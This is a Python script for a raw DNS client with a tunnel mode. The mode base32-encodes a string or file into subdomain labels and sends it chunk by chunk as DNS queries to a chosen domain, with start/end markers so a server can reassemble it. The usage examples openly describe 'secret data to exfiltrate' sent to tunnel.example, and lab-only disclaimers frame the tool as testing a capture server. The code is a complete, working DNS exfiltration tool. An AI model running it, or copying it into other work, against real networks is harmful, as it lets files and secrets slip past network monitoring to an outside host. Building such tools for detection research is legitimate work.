#!/usr/bin/env python3
"""dns-tunnel -- raw DNS test client for the split-horizon / tunnelling server.

Part of the dns-tunnel project. Run from a test host pointed at your lab
server. Builds DNS packets BYTE-BY-BYTE with struct + socket: it does NOT use
any resolver library, the OS resolver, or a platform DLL, so behaviour is
identical on Windows, Linux and macOS and you control every bit on the wire.

Two modes:

  1. Single query -- send one question and decode the answer:

       python dns_test_client.py --server 10.0.0.53 example.com A
       python dns_test_client.py --server 10.0.0.53 foo.tunnel.example TXT
       python dns_test_client.py --server 10.0.0.53 --tcp big.tunnel.example TXT

  2. Tunnel mode -- base32-encode a payload, chunk it into subdomain labels,
     and fire one query per chunk at <seqhex>.<chunk>.<domain>. This is what
     produces the per-chunk LOCAL log lines on the server.

       python dns_test_client.py --server 10.0.0.53 --tunnel \
           --domain tunnel.example --data "secret data to exfiltrate" --type A

       python dns_test_client.py --server 10.0.0.53 --tunnel \
           --domain tunnel.example --file ./payload.bin --type TXT --delay 0.1

Bracketed capture (--bracket):

  The matching server supports triggered capture: a 'start.<domain>' query
  opens a capture session and an 'end.<domain>' query closes it, after which
  the server reassembles the chunks back into the original bytes. Adding
  --bracket to a tunnel run sends those two marker queries automatically,
  before the first chunk and after the last, so one invocation produces one
  self-contained capture file on the server:

       python dns_test_client.py --server 10.0.0.53 --tunnel \
           --domain tunnel.example --data "exfiltrate me over dns" --bracket

  The marker labels default to 'start' / 'end' and must match the server's
  CAPTURE_START / CAPTURE_END settings; override with --start-label /
  --end-label if you changed them on the server. You can also send the markers
  by hand as ordinary single queries (e.g. to bracket traffic from a different
  tool):

       python dns_test_client.py --server 10.0.0.53 start.tunnel.example A
       ...run your other tunnelling tool...
       python dns_test_client.py --server 10.0.0.53 end.tunnel.example A

Large payloads (UDP):

  The client always sends chunks sequentially -- one query, wait for the
  response, then the next -- so at most one packet is ever in the server's
  receive queue at once. UDP drops are therefore rare in a direct single-client
  run, but can occur under multi-client load or on lossy paths.

  When a chunk query fails (any exception) it is retried up to --retries times
  (default 2) with linear back-off before being reported as lost. The server
  detects gaps in the sequence numbers on close and writes a
  "reassembly aborted: N chunk(s) missing" line to the .log instead of
  producing a corrupted .bin -- check the .log first if no .bin appears.

  Note: --delay does NOT reduce buffer pressure in sequential mode. It throttles
  overall throughput and gives the server longer gaps between packets, but has
  no effect on how many packets sit in the kernel queue at any instant.

  Two reliable alternatives for large or lossy payloads:

    --tcp         switch transport to TCP (ordered, reliable, no drops):
       python dns_test_client.py --server 10.0.0.53 --tunnel \
           --domain tunnel.example --file big.bin --bracket --tcp

    --delay N     pace queries to stay within server throughput (e.g. 0.005 s):
       python dns_test_client.py --server 10.0.0.53 --tunnel \
           --domain tunnel.example --file big.bin --bracket --delay 0.005

  A warning is printed automatically when chunk count exceeds 2 000 over UDP
  without --delay.

Lab use only -- point it at your own test server.
"""

import argparse
import base64
import random
import socket
import struct
import sys
import time

# QTYPE name <-> number
QTYPES = {
    "A": 1, "NS": 2, "CNAME": 5, "SOA": 6, "PTR": 12, "MX": 15,
    "TXT": 16, "AAAA": 28, "SRV": 33, "ANY": 255,
}
QTYPE_NAMES = {v: k for k, v in QTYPES.items()}

RCODES = {
    0: "NOERROR", 1: "FORMERR", 2: "SERVFAIL", 3: "NXDOMAIN",
    4: "NOTIMP", 5: "REFUSED",
}


# --------------------------------------------------------------------------
# Packet construction
# --------------------------------------------------------------------------
def encode_name(name):
    """Encode a domain name into DNS wire format (length-prefixed labels)."""
    out = bytearray()
    name = name.rstrip(".")
    if name:
        for label in name.split("."):
            label_b = label.encode("ascii", "strict")
            if not (1 <= len(label_b) <= 63):
                raise ValueError("label %r out of range (1..63)" % label)
            out.append(len(label_b))
            out.extend(label_b)
    out.append(0)  # root
    return bytes(out)


def build_query(name, qtype, txid=None):
    """Build a complete DNS query message (one question, recursion desired)."""
    if txid is None:
        txid = random.randint(0, 0xFFFF)
    flags = 0x0100              # QR=0, Opcode=0, RD=1
    header = struct.pack(">HHHHHH", txid, flags, 1, 0, 0, 0)
    question = encode_name(name) + struct.pack(">HH", qtype, 1)  # QTYPE, IN
    return txid, header + question


# --------------------------------------------------------------------------
# Response parsing
# --------------------------------------------------------------------------
def decode_name(buf, offset):
    """Decode a (possibly compressed) name. Returns (name, next_offset)."""
    labels = []
    jumped = False
    next_offset = offset
    seen = 0
    while True:
        if offset >= len(buf):
            raise ValueError("truncated name")
        length = buf[offset]
        if length & 0xC0 == 0xC0:                     # compression pointer
            if offset + 1 >= len(buf):
                raise ValueError("truncated pointer")
            pointer = ((length & 0x3F) << 8) | buf[offset + 1]
            if not jumped:
                next_offset = offset + 2
            offset = pointer
            jumped = True
            seen += 1
            if seen > 64:
                raise ValueError("compression loop")
            continue
        if length == 0:                               # end of name
            offset += 1
            if not jumped:
                next_offset = offset
            break
        offset += 1
        labels.append(buf[offset:offset + length].decode("ascii", "replace"))
        offset += length
        if not jumped:
            next_offset = offset
    return ".".join(labels) if labels else ".", next_offset


def decode_rdata(rtype, rdata, buf, rdata_offset):
    if rtype == 1 and len(rdata) == 4:                # A
        return ".".join(str(b) for b in rdata)
    if rtype == 28 and len(rdata) == 16:              # AAAA
        return socket.inet_ntop(socket.AF_INET6, rdata)
    if rtype in (5, 2, 12):                            # CNAME / NS / PTR
        name, _ = decode_name(buf, rdata_offset)
        return name
    if rtype == 15 and len(rdata) >= 3:               # MX
        pref = struct.unpack(">H", rdata[:2])[0]
        name, _ = decode_name(buf, rdata_offset + 2)
        return "%d %s" % (pref, name)
    if rtype == 16:                                   # TXT
        parts, i = [], 0
        while i < len(rdata):
            slen = rdata[i]
            parts.append(rdata[i + 1:i + 1 + slen].decode("ascii", "replace"))
            i += 1 + slen
        return '"' + '" "'.join(parts) + '"'
    return rdata.hex()                                # fallback


def parse_response(buf):
    txid, flags, qd, an, ns, ar = struct.unpack(">HHHHHH", buf[:12])
    rcode = flags & 0x0F
    offset = 12

    # skip questions
    for _ in range(qd):
        _, offset = decode_name(buf, offset)
        offset += 4  # QTYPE + QCLASS

    answers = []
    for _ in range(an):
        name, offset = decode_name(buf, offset)
        rtype, rclass, ttl, rdlen = struct.unpack(">HHIH", buf[offset:offset + 10])
        offset += 10
        if offset + rdlen > len(buf):
            raise ValueError("truncated rdata: declared %d bytes but only %d remain"
                             % (rdlen, len(buf) - offset))
        rdata = buf[offset:offset + rdlen]
        value = decode_rdata(rtype, rdata, buf, offset)
        offset += rdlen
        answers.append((name, QTYPE_NAMES.get(rtype, str(rtype)), ttl, value))

    return {
        "txid": txid,
        "rcode": rcode,
        "rcode_name": RCODES.get(rcode, str(rcode)),
        "ancount": an,
        "answers": answers,
    }


# --------------------------------------------------------------------------
# Transport
# --------------------------------------------------------------------------
def send_udp(server, port, packet, timeout):
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.settimeout(timeout)
        s.sendto(packet, (server, port))
        data, _ = s.recvfrom(65535)
    return data


def send_tcp(server, port, packet, timeout):
    framed = struct.pack(">H", len(packet)) + packet
    with socket.create_connection((server, port), timeout) as s:
        s.settimeout(timeout)
        s.sendall(framed)
        hdr = _recv_exact(s, 2)
        (length,) = struct.unpack(">H", hdr)
        return _recv_exact(s, length)


def _recv_exact(sock, n):
    chunks = bytearray()
    while len(chunks) < n:
        part = sock.recv(n - len(chunks))
        if not part:
            raise ConnectionError("connection closed early")
        chunks.extend(part)
    return bytes(chunks)


def hexdump(data):
    out = []
    for i in range(0, len(data), 16):
        chunk = data[i:i + 16]
        hexpart = " ".join("%02x" % b for b in chunk)
        ascii_ = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
        out.append("  %04x  %-47s  %s" % (i, hexpart, ascii_))
    return "\n".join(out)


def query(server, port, name, qtype_name, tcp, timeout, verbose=False):
    qtype = QTYPES[qtype_name]
    txid, packet = build_query(name, qtype, txid=random.randint(0, 0xFFFF))
    if verbose:
        print(">>> query %s %s (id=0x%04x, %d bytes, %s)"
              % (name, qtype_name, txid, len(packet), "TCP" if tcp else "UDP"))
        print(hexdump(packet))
    sender = send_tcp if tcp else send_udp
    data = sender(server, port, packet, timeout)
    if verbose:
        print("<<< response (%d bytes)" % len(data))
        print(hexdump(data))
    result = parse_response(data)
    if result["txid"] != txid:
        raise ValueError("TXID mismatch: sent 0x%04x, got 0x%04x" % (txid, result["txid"]))
    return result


def print_result(name, qtype_name, result):
    print("%-55s %-5s -> %s (%d answer%s)"
          % (name, qtype_name, result["rcode_name"], result["ancount"],
             "" if result["ancount"] == 1 else "s"))
    for rname, rtype, ttl, value in result["answers"]:
        print("    %-40s %-5s ttl=%-5d %s" % (rname, rtype, ttl, value))


# --------------------------------------------------------------------------
# Tunnel mode
# --------------------------------------------------------------------------
def b32_labels(data, label_len):
    """base32-encode bytes (lowercase, no padding) and split into DNS labels."""
    enc = base64.b32encode(data).decode("ascii").lower().rstrip("=")
    return [enc[i:i + label_len] for i in range(0, len(enc), label_len)]


def _send_chunk(server, port, name, qtype_name, tcp, timeout, delay, verbose, retries):
    """Send one chunk query, retrying on failure with linear back-off.

    Returns (result, attempts_used). Raises the last exception when all
    retries are exhausted.
    """
    last_exc = None
    for attempt in range(retries + 1):
        try:
            return query(server, port, name, qtype_name, tcp, timeout, verbose), attempt
        except Exception as exc:
            last_exc = exc
            if attempt < retries:
                time.sleep(max(0.1, delay) * (attempt + 1))
    raise last_exc


def tunnel_send(server, port, domain, data, qtype_name, label_len,
                tcp, timeout, delay, verbose, bracket=False,
                start_label="start", end_label="end", settle=0.3,
                retries=2):
    domain = domain.rstrip(".")
    labels = b32_labels(data, label_len)
    print("Tunnelling %d bytes -> %d chunk(s) under .%s as %s queries\n"
          % (len(data), len(labels), domain, qtype_name))
    if not tcp and not delay and len(labels) > 2000:
        print("  [!] Large payload over UDP (%d chunks) with no --delay. "
              "Consider --tcp for reliable delivery.\n" % len(labels))

    if bracket:
        marker = "%s.%s" % (start_label, domain)
        try:
            query(server, port, marker, qtype_name, tcp, timeout, verbose)
            print("  [start] sent %s" % marker)
        except Exception as exc:
            print("  [start] ERROR: %s" % exc)

    ok = 0
    for seq, chunk in enumerate(labels):
        name = "%x.%s.%s" % (seq, chunk, domain)
        if len(name) > 253:
            print("  [!] chunk %d makes the name too long (%d bytes); "
                  "reduce --label-len" % (seq, len(name)))
            continue
        try:
            result, attempts = _send_chunk(
                server, port, name, qtype_name, tcp, timeout, delay, verbose, retries)
            ok += 1
            tag = result["rcode_name"]
            ans = result["answers"][0][3] if result["answers"] else ""
            note = (" [retried %dx]" % attempts) if attempts else ""
            label = chunk[:40] + ("…" if len(chunk) > 40 else "")
            print("  [%3d/%d] %-55s %s %s%s" % (seq + 1, len(labels), label, tag, ans, note))
        except Exception as exc:
            print("  [%3d/%d] FAILED after %d attempt(s): %s"
                  % (seq + 1, len(labels), retries + 1, exc))
        if delay:
            time.sleep(delay)

    if bracket:
        # let any in-flight chunk queries land before the end marker, so a
        # trailing chunk can't be overtaken by 'end' under UDP reordering.
        time.sleep(max(settle, delay))
        marker = "%s.%s" % (end_label, domain)
        try:
            query(server, port, marker, qtype_name, tcp, timeout, verbose)
            print("  [end]   sent %s" % marker)
        except Exception as exc:
            print("  [end]   ERROR: %s" % exc)

    print("\nSent %d/%d chunks. Check the server log for the matching LOCAL lines."
          % (ok, len(labels)))


# --------------------------------------------------------------------------
# CLI
# --------------------------------------------------------------------------
def main():
    p = argparse.ArgumentParser(
        prog="dns_test_client.py",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        description="Raw DNS test client (pure stdlib, no resolver library).\n"
                    "Builds DNS packets directly, so it does not depend on dig,\n"
                    "nslookup, the OS resolver, or any platform DLL.",
        epilog="""\
examples:
  single query (forwarded upstream by the server):
    dns_test_client.py --server 10.0.0.53 example.com A

  single query against the local zone, over TCP, with a hex dump:
    dns_test_client.py --server 10.0.0.53 --tcp -v foo.tunnel.example TXT

  tunnel a string payload (one query per base32 chunk):
    dns_test_client.py --server 10.0.0.53 --tunnel \\
        --domain tunnel.example --data "secret data" --type A

  tunnel a file and pace the queries:
    dns_test_client.py --server 10.0.0.53 --tunnel \\
        --domain tunnel.example --file payload.bin --type TXT --delay 0.1

  tunnel WITH bracketed capture (auto start/end markers -> one capture
  file on the server, reassembled back to the original bytes):
    dns_test_client.py --server 10.0.0.53 --tunnel \\
        --domain tunnel.example --data "exfiltrate me" --bracket

  send capture markers by hand (e.g. to bracket another tool's traffic):
    dns_test_client.py --server 10.0.0.53 start.tunnel.example A
    dns_test_client.py --server 10.0.0.53 end.tunnel.example A

Lab use only -- point it at a DNS server you own and are authorised to test.
""")

    p.add_argument("name", nargs="?",
                   help="name to query (single-query mode)")
    p.add_argument("qtype", nargs="?", default="A",
                   help="query type for single-query mode (default: A)")

    conn = p.add_argument_group("connection")
    conn.add_argument("--server", required=True, help="DNS server IP to query")
    conn.add_argument("--port", type=int, default=53,
                      help="server port (default: 53)")
    conn.add_argument("--tcp", action="store_true",
                      help="use TCP instead of UDP")
    conn.add_argument("--timeout", type=float, default=5.0,
                      help="per-query timeout in seconds (default: 5)")
    conn.add_argument("--type", dest="rtype",
                      help="query type; overrides the positional qtype and "
                           "sets the type used for tunnel queries "
                           "(A, TXT, AAAA, CNAME, NS, MX, ...)")
    conn.add_argument("--verbose", "-v", action="store_true",
                      help="hex-dump the raw query and response bytes")

    tun = p.add_argument_group(
        "tunnel mode",
        "encode a payload into subdomain labels and send one query per chunk")
    tun.add_argument("--tunnel", action="store_true",
                     help="enable tunnel mode (requires --domain and "
                          "--data or --file)")
    tun.add_argument("--domain", help="base domain to tunnel under, e.g. "
                                      "tunnel.example")
    tun.add_argument("--data", help="string payload to send")
    tun.add_argument("--file", help="file whose bytes are sent as the payload")
    tun.add_argument("--label-len", type=int, default=60,
                     help="max base32 chars per label, 1-63 (default: 60)")
    tun.add_argument("--delay", type=float, default=0.0,
                     help="seconds to wait between chunk queries (default: 0)")
    tun.add_argument("--retries", type=int, default=2,
                     help="times to retry a failed chunk before giving up "
                          "(default: 2); failed chunks are retried with "
                          "linear back-off so transient drops don't abort "
                          "a long capture")

    cap = p.add_argument_group(
        "bracketed capture",
        "trigger the server's start/end capture around a tunnel run")
    cap.add_argument("--bracket", action="store_true",
                     help="send a start marker before and an end marker after "
                          "the tunnel run, so the server records one "
                          "self-contained, reassembled capture")
    cap.add_argument("--start-label", default="start",
                     help="left-most label of the start marker; must match the "
                          "server CAPTURE_START (default: start)")
    cap.add_argument("--end-label", default="end",
                     help="left-most label of the end marker; must match the "
                          "server CAPTURE_END (default: end)")
    cap.add_argument("--settle", type=float, default=0.3,
                     help="seconds to wait after the last chunk before sending "
                          "the end marker, so trailing chunks arrive first "
                          "(default: 0.3)")

    args = p.parse_args()

    qtype_name = (args.rtype or args.qtype or "A").upper()
    if qtype_name not in QTYPES:
        p.error("unknown query type %r (known: %s)"
                % (qtype_name, ", ".join(sorted(QTYPES))))
    if not (1 <= args.label_len <= 63):
        p.error("--label-len must be between 1 and 63")

    try:
        if args.tunnel:
            if not args.domain:
                p.error("--tunnel requires --domain")
            if args.file:
                with open(args.file, "rb") as fh:
                    payload = fh.read()
            elif args.data is not None:
                payload = args.data.encode("utf-8")
            else:
                p.error("--tunnel requires --data or --file")
            tunnel_send(args.server, args.port, args.domain, payload,
                        qtype_name, args.label_len, args.tcp, args.timeout,
                        args.delay, args.verbose, bracket=args.bracket,
                        start_label=args.start_label, end_label=args.end_label,
                        settle=args.settle, retries=args.retries)
        else:
            if not args.name:
                p.error("provide a name to query, or use --tunnel")
            result = query(args.server, args.port, args.name, qtype_name,
                           args.tcp, args.timeout, args.verbose)
            print_result(args.name, qtype_name, result)
    except socket.timeout:
        print("ERROR: timed out waiting for %s:%d" % (args.server, args.port))
        sys.exit(1)
    except OSError as exc:
        print("ERROR: %s" % exc)
        sys.exit(1)


if __name__ == "__main__":
    main()
